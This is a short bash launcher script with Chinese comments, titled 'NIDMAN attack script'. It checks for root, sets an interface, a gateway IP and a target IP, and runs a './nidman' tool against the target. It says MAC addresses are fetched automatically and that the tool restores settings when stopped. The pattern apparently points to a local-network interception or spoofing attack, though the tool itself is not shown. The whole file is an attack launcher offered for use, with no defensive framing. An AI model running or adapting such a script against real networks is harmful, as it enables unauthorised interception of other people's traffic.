#!/bin/bash

# 這個腳本展示如何使用改進後的 nidman 工具

echo "=== NIDMAN 攻擊腳本 ==="
echo ""

# 檢查 root 權限
if [ "$EUID" -ne 0 ]; then 
    echo "請使用 sudo 執行此腳本"
    exit 1
fi

# 設定變數
INTERFACE="enp0s3"
GATEWAY="192.168.0.1"
TARGET="192.168.0.156"

echo "網路介面: $INTERFACE"
echo "閘道 IP: $GATEWAY"
echo "目標 IP: $TARGET"
echo ""
echo "程式將自動獲取 MAC 地址"
echo ""
echo "按 Ctrl+C 停止攻擊,程式會自動恢復設定"
echo ""
read -p "按 Enter 開始攻擊..."

# 執行攻擊
./nidman $INTERFACE $GATEWAY $TARGET
